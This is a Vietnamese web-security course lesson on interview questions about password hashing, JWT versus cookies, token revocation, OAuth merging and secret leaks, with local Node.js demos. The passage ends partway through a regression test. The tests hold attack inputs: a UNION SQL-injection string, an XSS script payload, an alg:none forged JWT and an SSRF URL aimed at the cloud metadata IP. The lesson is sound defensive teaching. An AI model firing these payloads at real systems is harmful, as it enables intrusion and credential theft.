<p>Bây giờ hãy chuẩn bị kỹ bốn câu trả lời trọng tâm sau:</p>
<ol>
<li><strong>"Phân biệt Encoding, Encryption và Hashing — và nên lưu mật khẩu người dùng thế nào?"</strong><br>
<em>R-E-F-T:</em> <strong>Encoding (mã hoá định dạng</strong> như Base64, URL encoding) đảo ngược được bởi bất kỳ ai mà không cần khoá — chỉ để truyền dữ liệu, không có tác dụng bảo mật. <strong>Encryption (mã hoá hai chiều</strong> như AES-GCM) đảo ngược được <em>khi có khoá</em> — dùng cho dữ liệu cần đọc lại (như OAuth token lưu trong CSDL). <strong>Hashing (băm một chiều)</strong> không đảo ngược được. Với mật khẩu, tuyệt đối không dùng hàm băm nhanh như MD5 hay SHA-256 (GPU dò hàng tỷ lần mỗi giây); phải dùng <strong>hàm băm mật khẩu chậm, có cost factor (hệ số chi phí)</strong>: ưu tiên <code>Argon2id</code> hoặc <code>scrypt</code> vì còn <strong>tốn bộ nhớ (memory-hard</strong>, kháng GPU/ASIC), còn <code>bcrypt</code> là lựa chọn chấp nhận được và rất hay gặp (dùng cost &ge; 12), dù bản thân <code>bcrypt</code> chỉ chậm và chỉnh được cost chứ không memory-hard. Luôn kèm <strong>salt (chuỗi ngẫu nhiên) riêng cho từng người dùng</strong> (để hai mật khẩu giống nhau ra hai chuỗi băm khác nhau, vô hiệu hoá bảng cầu vồng — rainbow table) và so sánh thời gian hằng số (<a href="/courses/web-security/learn?lessonSlug=sec-4-1-mat-khau">Bài 4.1</a>, <a href="/courses/applied-cryptography">khoá Applied Cryptography</a>).</li>
<li><strong>"So sánh Session Cookie với JWT — và ứng dụng web nên lưu token ở đâu trên trình duyệt?"</strong><br>
<em>R-E-F-T:</em> Session phía server chỉ đặt một mã phiên ngẫu nhiên (opaque ID) trong cookie; mỗi request tra Redis/CSDL nên đăng xuất tức thì rất dễ. JWT phi trạng thái (stateless) mang các trường thông tin có chữ ký (nhớ: phần payload của JWT chỉ là Base64URL, <em>không</em> được mã hoá — không bao giờ nhét bí mật vào đó!). Trên trình duyệt, lưu JWT trong <code>localStorage</code> khiến bất kỳ lỗi XSS nào cũng lấy được trong 1 dòng lệnh (<code>localStorage.getItem('token')</code>). Nên ưu tiên cookie <code>HttpOnly; Secure; SameSite=Lax</code> (JavaScript không đọc được) kết hợp chống CSRF (<a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Bài 4.2</a>, <a href="/courses/web-security/learn?lessonSlug=sec-4-3-jwt">Bài 4.3</a>).</li>
<li><strong>"Nếu người dùng đổi mật khẩu hoặc bị mất JWT, làm sao thu hồi trước khi hết hạn <code>exp</code>?"</strong><br>
<em>R-E-F-T:</em> Kết hợp ba chốt: (1) giữ access token sống ngắn (ví dụ 5–15 phút); (2) lưu refresh token phía server (dạng đã băm trong CSDL/Redis) kèm <strong>xoay vòng refresh token (refresh token rotation</strong> — mỗi lần gia hạn cấp refresh token mới và huỷ token cũ ngay, nên nếu token cũ bị dùng lại sẽ phát hiện bị cắp và ngắt phiên); (3) nhúng trường <code>roleVersion</code> / <code>tokenVersion</code> (<code>rv</code>) vào JWT rồi đối chiếu với CSDL/Redis trên các tuyến bảo vệ và <code>/auth/refresh</code> — tăng <code>roleVersion</code> khi đổi mật khẩu, đổi vai trò hoặc bấm "Đăng xuất mọi thiết bị" sẽ vô hiệu hoá toàn bộ token cũ tức thì như sơ đồ 4 bước ở trên.</li>
<li><strong>"Khi tích hợp đăng nhập Google/OAuth 2.0 có những cái bẫy bảo mật nào?"</strong><br>
<em>R-E-F-T:</em> Luôn kiểm tham số <code>state</code> (chuỗi ngẫu nhiên gắn với phiên trình duyệt để chặn login CSRF) và dùng <strong>PKCE</strong> (Proof Key for Code Exchange — cặp <code>code_verifier</code>/<code>code_challenge</code> chứng minh chính client khởi tạo đăng nhập là bên đổi mã uỷ quyền, chặn đánh cắp auth code), kiểm nhà cung cấp trả về tường minh <code>email_verified: true</code> (chứng minh người dùng thật sự sở hữu hộp thư đó), và chặn <strong>pre-account hijacking</strong> khi tự gộp tài khoản theo email: nếu tài khoản nội bộ cùng email <em>chưa xác thực</em>, phải xoá mật khẩu cũ (<code>password_hash = NULL</code>) và tăng <code>role_version</code>.</li>
</ol>

<p>Demo 3 chứng minh trực tiếp cả bốn câu trả lời trên <code>127.0.0.1:18573</code>: băm <code>scrypt</code> có salt ngẫu nhiên, cờ <code>Set-Cookie</code> an toàn, thu hồi JWT tức thì bằng <code>roleVersion</code> khi đổi mật khẩu và xoá mật khẩu cũ khi gộp OAuth vào tài khoản chưa xác thực:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-4-phong-van/03-auth-session-interview-lab.mjs</span>
<span class="tok-comment">// Demo cục bộ (127.0.0.1:18573) chứng minh 4 câu hỏi xoáy hay gặp nhất về Xác thực &amp; Phiên:</span>
<span class="tok-comment">// (A) scrypt + salt ngẫu nhiên + timingSafeEqual, (B) cờ cookie HttpOnly/Secure/SameSite,</span>
<span class="tok-comment">// (C) thu hồi JWT qua roleVersion khi đổi mật khẩu, (D) vá lỗi gộp OAuth tài khoản chưa xác thực.</span>
import http from 'node:http';
import crypto from 'node:crypto';
import { DatabaseSync } from 'node:sqlite';

const PORT = 18573;
const JWT_SECRET = 'demo-auth-session-secret';

const db = new DatabaseSync(':memory:');
db.exec(&#96;
  CREATE TABLE users (
    id TEXT PRIMARY KEY,
    email TEXT UNIQUE NOT NULL,
    password_hash TEXT,
    email_verified INTEGER NOT NULL DEFAULT 0,
    role_version INTEGER NOT NULL DEFAULT 1
  );
&#96;);

function hashPassword(plain) {
  const salt = crypto.randomBytes(16).toString('hex');
  const derived = crypto.scryptSync(plain, salt, 32).toString('hex');
  return &#96;scrypt:&#36;{salt}:&#36;{derived}&#96;;
}

function verifyPassword(plain, stored) {
  if (!stored || !stored.startsWith('scrypt:')) return false;
  const [, salt, hexHash] = stored.split(':');
  const expected = Buffer.from(hexHash, 'hex');
  const actual = crypto.scryptSync(plain, salt, 32);
  return expected.length === actual.length &amp;&amp; crypto.timingSafeEqual(expected, actual);
}

function signToken(payload) {
  const h = Buffer.from(JSON.stringify({ alg: 'HS256', typ: 'JWT' })).toString('base64url');
  const b = Buffer.from(JSON.stringify(payload)).toString('base64url');
  const s = crypto.createHmac('sha256', JWT_SECRET).update(&#96;&#36;{h}.&#36;{b}&#96;).digest('base64url');
  return &#96;&#36;{h}.&#36;{b}.&#36;{s}&#96;;
}

function verifyTokenWithVersion(authHeader) {
  const token = (authHeader || '').replace(/^Bearer /, '');
  const parts = token.split('.');
  if (parts.length !== 3 || !parts[2]) return { ok: false, code: 'INVALID_TOKEN' };
  const expected = crypto.createHmac('sha256', JWT_SECRET).update(&#96;&#36;{parts[0]}.&#36;{parts[1]}&#96;).digest();
  const provided = Buffer.from(parts[2], 'base64url');
  if (expected.length !== provided.length || !crypto.timingSafeEqual(expected, provided)) {
    return { ok: false, code: 'BAD_SIGNATURE' };
  }
  const payload = JSON.parse(Buffer.from(parts[1], 'base64url').toString('utf8'));
  const user = db.prepare('SELECT id, email, role_version FROM users WHERE id = ?').get(payload.sub);
  if (!user) return { ok: false, code: 'USER_NOT_FOUND' };
  if (payload.rv !== user.role_version) return { ok: false, code: 'SESSION_REVOKED' };
  return { ok: true, user };
}

function readJson(req) {
  return new Promise((resolve) =&gt; {
    let raw = '';
    req.on('data', (c) =&gt; (raw += c));
    req.on('end', () =&gt; {
      try { resolve(raw ? JSON.parse(raw) : {}); } catch { resolve({}); }
    });
  });
}

function sendJson(res, status, data, extraHeaders = {}) {
  res.writeHead(status, { 'Content-Type': 'application/json', ...extraHeaders });
  res.end(JSON.stringify(data));
}

<span class="tok-comment">// Khởi tạo tài khoản An (đã xác thực email)</span>
db.prepare('INSERT INTO users (id, email, password_hash, email_verified, role_version) VALUES (?, ?, ?, 1, 1)')
  .run('u-an', 'an@fpt.edu.vn', hashPassword('OldPass!2026#'));

const server = http.createServer(async (req, res) =&gt; {
  const url = new URL(req.url, &#96;http://127.0.0.1:&#36;{PORT}&#96;);

  if (req.method === 'POST' &amp;&amp; url.pathname === '/auth/register') {
    const { id, email, password } = await readJson(req);
    db.prepare('INSERT INTO users (id, email, password_hash, email_verified, role_version) VALUES (?, ?, ?, 0, 1)')
      .run(id, email, hashPassword(password));
    return sendJson(res, 201, { id, email, emailVerified: false });
  }

  if (req.method === 'POST' &amp;&amp; url.pathname === '/auth/login') {
    const { email, password } = await readJson(req);
    const user = db.prepare('SELECT * FROM users WHERE email = ?').get(email);
    if (!user) return sendJson(res, 401, { error: 'INVALID_CREDENTIALS' });
    if (!user.email_verified) return sendJson(res, 403, { error: 'EMAIL_NOT_VERIFIED' });
    if (!user.password_hash) return sendJson(res, 401, { error: 'PASSWORD_LOGIN_DISABLED' });
    if (!verifyPassword(password, user.password_hash)) return sendJson(res, 401, { error: 'INVALID_CREDENTIALS' });

    const token = signToken({ sub: user.id, rv: user.role_version });
    const sid = crypto.randomBytes(16).toString('hex');
    return sendJson(
      res,
      200,
      { token, roleVersion: user.role_version },
      { 'Set-Cookie': &#96;sid=&#36;{sid}; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=3600&#96; }
    );
  }

  if (req.method === 'GET' &amp;&amp; url.pathname === '/api/me') {
    const check = verifyTokenWithVersion(req.headers.authorization);
    if (!check.ok) return sendJson(res, 401, { error: check.code });
    return sendJson(res, 200, { id: check.user.id, email: check.user.email, roleVersion: check.user.role_version });
  }

  if (req.method === 'POST' &amp;&amp; url.pathname === '/auth/change-password') {
    const check = verifyTokenWithVersion(req.headers.authorization);
    if (!check.ok) return sendJson(res, 401, { error: check.code });
    const { newPassword } = await readJson(req);
    db.prepare('UPDATE users SET password_hash = ?, role_version = role_version + 1 WHERE id = ?')
      .run(hashPassword(newPassword), check.user.id);
    const updated = db.prepare('SELECT role_version FROM users WHERE id = ?').get(check.user.id);
    const freshToken = signToken({ sub: check.user.id, rv: updated.role_version });
    return sendJson(res, 200, { message: 'PASSWORD_UPDATED', newRoleVersion: updated.role_version, freshToken });
  }

  <span class="tok-comment">// Đăng nhập OAuth: khi gộp vào tài khoản CHƯA xác thực email, xoá sạch mật khẩu đã đặt trước!</span>
  if (req.method === 'POST' &amp;&amp; url.pathname === '/auth/oauth/google') {
    const { email } = await readJson(req);
    const existing = db.prepare('SELECT * FROM users WHERE email = ?').get(email);
    if (existing &amp;&amp; existing.email_verified === 0) {
      db.prepare('UPDATE users SET email_verified = 1, password_hash = NULL, role_version = role_version + 1 WHERE id = ?')
        .run(existing.id);
      return sendJson(res, 200, { merged: true, clearedUnverifiedPassword: true });
    }
    return sendJson(res, 200, { merged: false });
  }

  sendJson(res, 404, { error: 'NOT_FOUND' });
});

await new Promise((r) =&gt; server.listen(PORT, '127.0.0.1', r));

try {
  const base = &#96;http://127.0.0.1:&#36;{PORT}&#96;;

  <span class="tok-comment">// Tình huống A: Cùng một mật khẩu băm 2 lần tạo ra 2 chuỗi băm có salt hoàn toàn khác nhau</span>
  const h1 = hashPassword('DemoPass!2026');
  const h2 = hashPassword('DemoPass!2026');
  console.log('[A] Salted scrypt hashes differ:', h1 !== h2, '| verify h1:', verifyPassword('DemoPass!2026', h1));

  <span class="tok-comment">// Tình huống B + C: Đăng nhập -&gt; xem cờ cookie -&gt; đổi mật khẩu -&gt; JWT cũ bị thu hồi ngay</span>
  const loginRes = await fetch(&#96;&#36;{base}/auth/login&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ email: 'an@fpt.edu.vn', password: 'OldPass!2026#' }),
  });
  const cookieHeader = loginRes.headers.get('set-cookie');
  const { token: oldToken } = await loginRes.json();
  const cookieFlags = cookieHeader.replace(/sid=[^;]+/, 'sid=&lt;redacted&gt;');
  console.log('[B] Hardened Set-Cookie:', cookieFlags);

  const beforeChange = await fetch(&#96;&#36;{base}/api/me&#96;, { headers: { Authorization: &#96;Bearer &#36;{oldToken}&#96; } });
  console.log('[C1] Before password change /api/me:', beforeChange.status, await beforeChange.text());

  const changeRes = await fetch(&#96;&#36;{base}/auth/change-password&#96;, {
    method: 'POST',
    headers: { Authorization: &#96;Bearer &#36;{oldToken}&#96;, 'Content-Type': 'application/json' },
    body: JSON.stringify({ newPassword: 'NewStrongPass!2026#' }),
  }).then((r) =&gt; r.json());
  console.log('[C2] Password changed, newRoleVersion:', changeRes.newRoleVersion);

  const afterOld = await fetch(&#96;&#36;{base}/api/me&#96;, { headers: { Authorization: &#96;Bearer &#36;{oldToken}&#96; } });
  console.log('[C3] Old JWT after password change:', afterOld.status, await afterOld.text());

  const afterNew = await fetch(&#96;&#36;{base}/api/me&#96;, { headers: { Authorization: &#96;Bearer &#36;{changeRes.freshToken}&#96; } });
  console.log('[C4] Fresh JWT after password change:', afterNew.status, await afterNew.text());

  <span class="tok-comment">// Tình huống D: Chặn chiếm tài khoản trước khi gộp OAuth</span>
  await fetch(&#96;&#36;{base}/auth/register&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ id: 'u-victim', email: 'victim@fpt.edu.vn', password: 'AttackerPassword!99' }),
  });
  const oauthRes = await fetch(&#96;&#36;{base}/auth/oauth/google&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ email: 'victim@fpt.edu.vn' }),
  }).then((r) =&gt; r.json());
  const attackerLogin = await fetch(&#96;&#36;{base}/auth/login&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ email: 'victim@fpt.edu.vn', password: 'AttackerPassword!99' }),
  });
  console.log('[D1] Victim Google OAuth merge:', JSON.stringify(oauthRes));
  console.log('[D2] Attacker pre-set password login:', attackerLogin.status, await attackerLogin.text());
} finally {
  server.close();
  db.close();
}</code></pre>

<p>Chạy <code>node chay/sec-10-4-phong-van/03-auth-session-interview-lab.mjs</code>:</p>
<div class="out">[A] Salted scrypt hashes differ: true | verify h1: true
[B] Hardened Set-Cookie: sid=&lt;redacted&gt;; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=3600
[C1] Before password change /api/me: 200 {"id":"u-an","email":"an@fpt.edu.vn","roleVersion":1}
[C2] Password changed, newRoleVersion: 2
[C3] Old JWT after password change: 401 {"error":"SESSION_REVOKED"}
[C4] Fresh JWT after password change: 200 {"id":"u-an","email":"an@fpt.edu.vn","roleVersion":2}
[D1] Victim Google OAuth merge: {"merged":true,"clearedUnverifiedPassword":true}
[D2] Attacker pre-set password login: 401 {"error":"PASSWORD_LOGIN_DISABLED"}</div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — nói rằng "Muốn đăng xuất với JWT thì frontend chỉ cần xoá token khỏi <code>localStorage</code>."</strong> Xoá token trên trình duyệt của người dùng <em>chẳng làm gì được</em> bản sao đã bị kẻ xấu lấy cắp hoặc đang mở trên máy khác — JWT đó vẫn còn hiệu lực tới tận lúc hết hạn <code>exp</code>. Hãy luôn trình bày cơ chế thu hồi ở phía server: thu hồi refresh token trong CSDL/Redis, giữ access token ngắn hạn, và đối chiếu <code>roleVersion</code> hoặc danh sách thu hồi (denylist) khi đổi mật khẩu, đổi quyền hay đăng xuất cưỡng bức.</p></div>

<h3>6. Ngân hàng câu hỏi C &amp; Thực hành (Phần 4): Bí mật, tải tệp, chuỗi cung ứng và chứng minh bằng <code>node:test</code></h3>
<p>Nhóm câu hỏi tình huống vận hành kiểm tra xem bạn có thật sự từng chạy web ngoài đời an toàn hay chưa — không chỉ học để làm bài trắc nghiệm:</p>
<ol>
<li><strong>"Bạn lỡ push tệp <code>.env</code> chứa chuỗi kết nối PostgreSQL và API key lên repo GitHub công khai. Trong 15 phút tiếp theo bạn làm gì?"</strong><br>
<em>R-E-F-T:</em> <strong>Tuyệt đối không dừng ở <code>git rm .env</code> hay <code>git revert</code></strong> — bí mật vẫn nằm nguyên trong lịch sử commit Git và các bot tự động quét repo công khai chỉ trong vài giây. <strong>Bước 1:</strong> Xoay vòng / thu hồi ngay lập tức mọi khoá API và mật khẩu CSDL bị lộ. <strong>Bước 2:</strong> Soát nhật ký kiểm toán (audit log) của nhà cung cấp và log truy cập CSDL xem đã có truy cập trái phép chưa. <strong>Bước 3:</strong> Dọn lịch sử Git (<code>git filter-repo</code>) nếu cần, thêm <code>.env</code> vào <code>.gitignore</code>, rồi bật <code>gitleaks</code> + GitHub secret scanning trong CI để không bao giờ lặp lại (<a href="/courses/web-security/learn?lessonSlug=sec-7-2-git">Bài 7.2</a>, <a href="/courses/web-security/learn?lessonSlug=sec-9-3-ung-pho">Bài 9.3</a>).</li>
<li><strong>"Bạn thiết kế luồng tải tệp (ảnh đại diện, PDF, video) an toàn như thế nào?"</strong><br>
<em>R-E-F-T:</em> Chặn kích thước tệp từ sớm, kiểm nội dung thật / magic bytes thay vì chỉ tin đuôi tệp hay <code>Content-Type</code> client khai, hạ các loại tệp web chủ động (<code>HTML</code>/<code>SVG</code>/<code>JS</code>) thành <code>application/octet-stream</code> hoặc phát tệp tải về từ tên miền media riêng kèm <code>Content-Disposition: attachment</code>, để server tự sinh khoá lưu trữ UUID gắn chặt với chủ sở hữu (ví dụ key lưu trong CSDL gắn <code>user_id</code> và so khớp tiền tố <code>key = uploads/&lt;userId&gt;/...</code> — không cho client tự chọn đường dẫn tuỳ ý hay nhận vơ key của người khác), đồng thời kiểm chủ sở hữu ở cả bước hoàn tất tải lên lẫn tác vụ dọn tệp rác định kỳ <em>(ví dụ kiến trúc trích từ dự án thật, không có trong demo cục bộ của bài)</em> (<a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Bài 6.2</a>).</li>
<li><strong>"Chiều thứ Sáu sắp phát hành mà <code>npm audit</code> báo 20 lỗ hổng. Bạn bỏ qua hay dừng phát hành?"</strong><br>
<em>R-E-F-T:</em> Không hoảng loạn mù quáng cũng không phớt lờ — <strong>phân loại (triage) trước</strong>. Tách <code>devDependencies</code> (công cụ build/test không chạy trên production) khỏi gói chạy thật; kiểm xem nhánh mã dính lỗi có thực sự chạm tới được (reachable) trong ứng dụng không; vá ngay các lỗi nghiêm trọng/cao chạm tới được ở production (kiểm lại bằng test và lockfile); các lỗi còn lại lên lịch cập nhật qua PR Dependabot/Renovate (<a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Bài 8.1</a>, <a href="/courses/web-security/learn?lessonSlug=sec-8-3-dependabot">Bài 8.3</a>).</li>
<li><strong>"Làm sao ghi log bảo mật đủ phát hiện tấn công mà không tự biến tệp log thành vụ lộ dữ liệu?"</strong><br>
<em>R-E-F-T:</em> Ghi log JSON có cấu trúc gồm thời gian, <code>requestId</code>, mã người dùng, tuyến API, mã trạng thái và kết quả (đăng nhập thất bại, đợt tăng <code>401</code>/<code>403</code>, đổi mật khẩu, đổi vai trò), đồng thời che sạch (redact) mật khẩu, header <code>Authorization</code>, cookie, refresh token và khoá API — kèm cảnh báo khi thấy bất thường (<a href="/courses/web-security/learn?lessonSlug=sec-9-1-log">Bài 9.1</a>, <a href="/courses/web-security/learn?lessonSlug=sec-9-2-phat-hien">Bài 9.2</a>).</li>
<li><strong>"Làm sao chặn tấn công brute-force (dò mật khẩu) và credential stuffing (nhồi cặp email/mật khẩu lộ) ở tuyến đăng nhập?"</strong><br>
<em>R-E-F-T:</em> <strong>(R)</strong> Tuyến <code>POST /auth/login</code> không giới hạn tốc độ cho phép bot thử liên tục hàng loạt mật khẩu vào một tài khoản (brute-force) hoặc thử các cặp email/mật khẩu lộ từ vụ rò rỉ khác (credential stuffing) (<strong>A07:2025 Lỗi xác thực</strong> &amp; <strong>A06:2025 Thiết kế kém an toàn</strong>). <strong>(E)</strong> Script tự động bắn hàng nghìn lượt đăng nhập mỗi phút — xoay IP để lách giới hạn chỉ theo IP — đồng thời lợi dụng thông báo lỗi chi tiết ("email không tồn tại" vs. "sai mật khẩu") để dò danh sách tài khoản thật. <strong>(F)</strong> Kết hợp nhiều lớp: đặt rate limit <strong>cả theo IP</strong> (lấy IP thật qua proxy tin cậy phía sau nginx, không tin bừa header <code>X-Forwarded-For</code> dễ giả mạo) <strong>lẫn theo tài khoản/email</strong>, áp dụng trễ tăng dần (backoff) hoặc khoá mềm tạm thời (soft lockout), trả <strong>thông báo lỗi chung chung</strong> (<code>Sai email hoặc mật khẩu</code>), và bật <strong>MFA / passkey</strong> cho tài khoản quan trọng. <strong>(T)</strong> Viết test tự động bắn 6 lần đăng nhập sai liên tiếp và khẳng định lần thứ 6 bị chặn bằng <code>429 Too Many Requests</code>, đồng thời nêu mặt đánh đổi là không khoá vĩnh viễn để tránh kẻ xấu lợi dụng DoS tài khoản người dùng thật (<a href="/courses/web-security/learn?lessonSlug=sec-4-4-brute-force">Bài 4.4</a>).</li>
</ol>

<p>Trong phỏng vấn, câu kết <em>"Và em khoá từng lỗi đã vá bằng bài test hồi quy tự động trong CI"</em> có sức nặng gấp nhiều lần khi bạn thực sự biết viết nó. Demo 4 chạy bộ 7 bài test bằng <code>node:test</code> phủ SQLi, XSS+CSP, IDOR, JWT <code>alg:none</code>, SSRF tới IP metadata, thu hồi <code>roleVersion</code> và xoá mật khẩu cũ khi gộp OAuth:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-4-phong-van/04-interview-defense-tests.mjs</span>
<span class="tok-comment">// Chạy bằng: node --test --test-reporter=spec chay/sec-10-4-phong-van/04-interview-defense-tests.mjs</span>
<span class="tok-comment">// Bộ 7 bài test hồi quy bảo mật bạn có thể trình diễn ngay trong phỏng vấn OJT/Junior backend.</span>
import test from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import crypto from 'node:crypto';
import net from 'node:net';
import { DatabaseSync } from 'node:sqlite';

const PORT = 18574;
const JWT_SECRET = 'demo-interview-test-suite-secret';
const ALLOWED_HOSTS = new Set(['docs.example.org']);

const db = new DatabaseSync(':memory:');
db.exec(&#96;
  CREATE TABLE users (id TEXT PRIMARY KEY, email TEXT UNIQUE, password_hash TEXT, email_verified INTEGER, role TEXT, role_version INTEGER);
  CREATE TABLE books (id INTEGER PRIMARY KEY, title TEXT);
  CREATE TABLE invoices (id TEXT PRIMARY KEY, owner_id TEXT, total INTEGER);
  INSERT INTO books VALUES (1, 'Web Security Essentials');
  INSERT INTO invoices VALUES ('inv-1', 'u-an', 200000), ('inv-2', 'u-binh', 1250000);
&#96;);

function hashPassword(plain) {
  const salt = crypto.randomBytes(16).toString('hex');
  return &#96;scrypt:&#36;{salt}:&#36;{crypto.scryptSync(plain, salt, 32).toString('hex')}&#96;;
}

function verifyPassword(plain, stored) {
  if (!stored) return false;
  const [, salt, hex] = stored.split(':');
  const a = Buffer.from(hex, 'hex');
  const b = crypto.scryptSync(plain, salt, 32);
  return a.length === b.length &amp;&amp; crypto.timingSafeEqual(a, b);
}

function signHs256(payload) {
  const h = Buffer.from(JSON.stringify({ alg: 'HS256', typ: 'JWT' })).toString('base64url');
  const b = Buffer.from(JSON.stringify(payload)).toString('base64url');
  const s = crypto.createHmac('sha256', JWT_SECRET).update(&#96;&#36;{h}.&#36;{b}&#96;).digest('base64url');
  return &#96;&#36;{h}.&#36;{b}.&#36;{s}&#96;;
}

function verifyJwt(authHeader) {
  const raw = (authHeader || '').replace(/^Bearer /, '');
  const parts = raw.split('.');
  if (parts.length !== 3 || !parts[2]) return null;
  try {
    const header = JSON.parse(Buffer.from(parts[0], 'base64url').toString('utf8'));
    if (header.alg !== 'HS256') return null;
    const expected = crypto.createHmac('sha256', JWT_SECRET).update(&#96;&#36;{parts[0]}.&#36;{parts[1]}&#96;).digest();
    const provided = Buffer.from(parts[2], 'base64url');
    if (expected.length !== provided.length || !crypto.timingSafeEqual(expected, provided)) return null;
    const payload = JSON.parse(Buffer.from(parts[1], 'base64url').toString('utf8'));
    const user = db.prepare('SELECT id, role, role_version FROM users WHERE id = ?').get(payload.sub);
    if (!user || payload.rv !== user.role_version) return null;
    return user;
  } catch {
    return null;
  }
}

function escapeHtml(s) {
  return String(s).replaceAll('&amp;', '&amp;amp;').replaceAll('&lt;', '&amp;lt;').replaceAll('&gt;', '&amp;gt;').replaceAll('"', '&amp;quot;').replaceAll("'", '&amp;#39;');
}

db.prepare('INSERT INTO users VALUES (?, ?, ?, 1, ?, 1)').run('u-an', 'an@fpt.edu.vn', hashPassword('AnPass!2026'), 'student');
db.prepare('INSERT INTO users VALUES (?, ?, ?, 0, ?, 1)').run('u-pre', 'pre@fpt.edu.vn', hashPassword('EvilPass!99'), 'student');

const server = http.createServer(async (req, res) =&gt; {
  const url = new URL(req.url, &#96;http://127.0.0.1:&#36;{PORT}&#96;);
  const send = (status, data) =&gt; {
    res.writeHead(status, { 'Content-Type': 'application/json', 'X-Content-Type-Options': 'nosniff' });
    res.end(JSON.stringify(data));
  };
  const body = await new Promise((resolve) =&gt; {
    let raw = '';
    req.on('data', (c) =&gt; (raw += c));
    req.on('end', () =&gt; { try { resolve(raw ? JSON.parse(raw) : {}); } catch { resolve({}); } });
  });

  if (req.method === 'GET' &amp;&amp; url.pathname === '/api/books') {
    const rows = db.prepare('SELECT id, title FROM books WHERE title LIKE ?').all(&#96;%&#36;{url.searchParams.get('q') || ''}%&#96;);
    return send(200, { rows });
  }
  if (req.method === 'GET' &amp;&amp; url.pathname === '/search') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Content-Security-Policy': "default-src 'self'" });
    return res.end(&#96;&lt;h1&gt;&#36;{escapeHtml(url.searchParams.get('term') || '')}&lt;/h1&gt;&#96;);
  }
  if (req.method === 'POST' &amp;&amp; url.pathname === '/auth/oauth-merge') {
    db.prepare('UPDATE users SET email_verified = 1, password_hash = NULL, role_version = role_version + 1 WHERE email = ? AND email_verified = 0')
      .run(body.email);
    return send(200, { ok: true });
  }
  if (req.method === 'POST' &amp;&amp; url.pathname === '/auth/login') {
    const u = db.prepare('SELECT * FROM users WHERE email = ?').get(body.email);
    if (!u || !u.email_verified || !u.password_hash || !verifyPassword(body.password, u.password_hash)) {
      return send(401, { error: 'INVALID_CREDENTIALS' });
    }
    return send(200, { token: signHs256({ sub: u.id, rv: u.role_version }) });
  }

  const user = verifyJwt(req.headers.authorization);
  if (!user) return send(401, { error: 'UNAUTHENTICATED' });

  if (req.method === 'GET' &amp;&amp; url.pathname.startsWith('/api/invoices/')) {
    const row = db.prepare('SELECT id, total FROM invoices WHERE id = ? AND owner_id = ?').get(url.pathname.split('/').pop(), user.id);
    return row ? send(200, { invoice: row }) : send(404, { error: 'INVOICE_NOT_FOUND' });
  }
  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/preview') {
    let parsed;
    try { parsed = new URL(String(body.url || '')); } catch { return send(400, { error: 'INVALID_URL' }); }
    if (parsed.protocol !== 'https:' || net.isIP(parsed.hostname) !== 0 || !ALLOWED_HOSTS.has(parsed.hostname)) {
      return send(400, { error: 'SSRF_BLOCKED' });
    }
    return send(200, { ok: true });
  }
  if (req.method === 'POST' &amp;&amp; url.pathname === '/auth/change-password') {
    db.prepare('UPDATE users SET password_hash = ?, role_version = role_version + 1 WHERE id = ?').run(hashPassword(body.newPassword), user.id);
    return send(200, { ok: true });
  }
  if (req.method === 'GET' &amp;&amp; url.pathname === '/api/me') return send(200, { id: user.id });
  send(404, { error: 'NOT_FOUND' });
});

test.before(async () =&gt; { await new Promise((r) =&gt; server.listen(PORT, '127.0.0.1', r)); });
test.after(() =&gt; { server.close(); db.close(); });

const base = &#96;http://127.0.0.1:&#36;{PORT}&#96;;
const anToken = () =&gt; signHs256({ sub: 'u-an', rv: 1 });

test('INT-01: Parameterized query blocks UNION SQL injection', async () =&gt; {
  const q = encodeURIComponent("' UNION SELECT email, password_hash FROM users --");
  const res = await fetch(&#96;&#36;{base}/api/books?q=&#36;{q}&#96;).then((r) =&gt; r.json());
  assert.deepEqual(res.rows, []);
});

test('INT-02: Reflected XSS is HTML-escaped and paired with CSP header', async () =&gt; {
  const res = await fetch(&#96;&#36;{base}/search?term=&#36;{encodeURIComponent('&lt;script&gt;alert(1)&lt;/script&gt;')}&#96;);
  const html = await res.text();
  assert.equal(html, '&lt;h1&gt;&amp;lt;script&amp;gt;alert(1)&amp;lt;/script&amp;gt;&lt;/h1&gt;');
  assert.equal(res.headers.get('content-security-policy'), "default-src 'self'");
});

test('INT-03: IDOR blocked when u-an requests u-binh invoice inv-2', async () =&gt; {
  const res = await fetch(&#96;&#36;{base}/api/invoices/inv-2&#96;, { headers: { Authorization: &#96;Bearer &#36;{anToken()}&#96; } });
  assert.equal(res.status, 404);
});

test('INT-04: Forged JWT with alg:none is rejected with 401', async () =&gt; {
  const h = Buffer.from(JSON.stringify({ alg: 'none', typ: 'JWT' })).toString('base64url');
  const b = Buffer.from(JSON.stringify({ sub: 'u-an', rv: 1 })).toString('base64url');
  const res = await fetch(&#96;&#36;{base}/api/me&#96;, { headers: { Authorization: &#96;Bearer &#36;{h}.&#36;{b}.&#96; } });
  assert.equal(res.status, 401);
});

test('INT-05: SSRF to cloud metadata IP 169.254.169.254 is blocked with 400', async () =&gt; {
  const res = await fetch(&#96;&#36;{base}/api/preview&#96;, {
    method: 'POST',
    headers: { Authorization: &#96;Bearer &#36;{anToken()}&#96;, 'Content-Type': 'application/json' },
    body: JSON.stringify({ url: 'http://169.254.169.254/latest/meta-data/' }),
  });
  assert.equal(res.status, 400);
});

test('INT-06: Password change bumps roleVersion and revokes old JWT immediately', async () =&gt; {
  const oldTok = anToken();
  const ch = await fetch(&#96;&#36;{base}/auth/change-password&#96;, {
    method: 'POST',
    headers: { Authorization: &#96;Bearer &#36;{oldTok}&#96;, 'Content-Type': 'application/json' },
    body: JSON.stringify({ newPassword: 'AnNewPass!2026' }),
  });
